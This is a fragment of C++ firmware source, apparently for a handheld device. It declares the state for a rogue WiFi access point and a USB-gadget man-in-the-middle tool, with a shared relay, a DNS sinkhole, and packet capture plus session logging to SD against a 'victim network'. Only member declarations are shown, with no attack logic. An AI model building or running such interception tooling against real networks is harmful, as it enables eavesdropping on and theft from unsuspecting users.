  WiFiServer https_{443};
  uint32_t   relays_ = 0, dnsQ_ = 0, lastDraw_ = 0, lastLog_ = 0;
  fs::File   pcap_;
  bool       pcapOn_ = false;
  uint32_t   pcapBytes_ = 0;
  uint32_t   lastTw_ = 0;                          // TIME_WAIT reaper cadence
  // live traffic log ring + full session log to SD (V1 parity)
  static constexpr int LOG_N = 40;
  String*    log_ = nullptr; int logHead_ = 0, logCount_ = 0;
  fs::File   logf_;
  // DNS resolve cache (V1 parity)
  static constexpr int DNS_N = 16;
  static constexpr uint32_t DNS_TTL = 120000UL;
  struct DnsEnt { char name[64]; uint32_t ip; uint32_t ts; };
  DnsEnt     dnsC_[DNS_N] = {};

  // Mode: V1 offered a WiFi rogue-AP MITM (its main one) AND a USB-gadget MITM.
  // V2 keeps the same shared relay/DNS/pcap engine for both; only the front-end
  // (softAP victim network vs USB NCM victim network) and the sinkhole IP differ.
  enum Mode : uint8_t { MSEL, MWIFI, MUSB };
  Mode       mode_ = MSEL;
  int        sel_ = 0;
  bool       started_ = false;    // relay engine is live (WiFi or USB front-end up)
  uint8_t    apA_ = 192, apB_ = 168, apC_ = 7, apD_ = 1;   // sinkhole/relay-side IP (USB=.7.1, WiFi=.4.1)
  int        apChan_ = 1;         // rogue AP channel (= STA channel in AP+STA)
};

}  // namespace evil
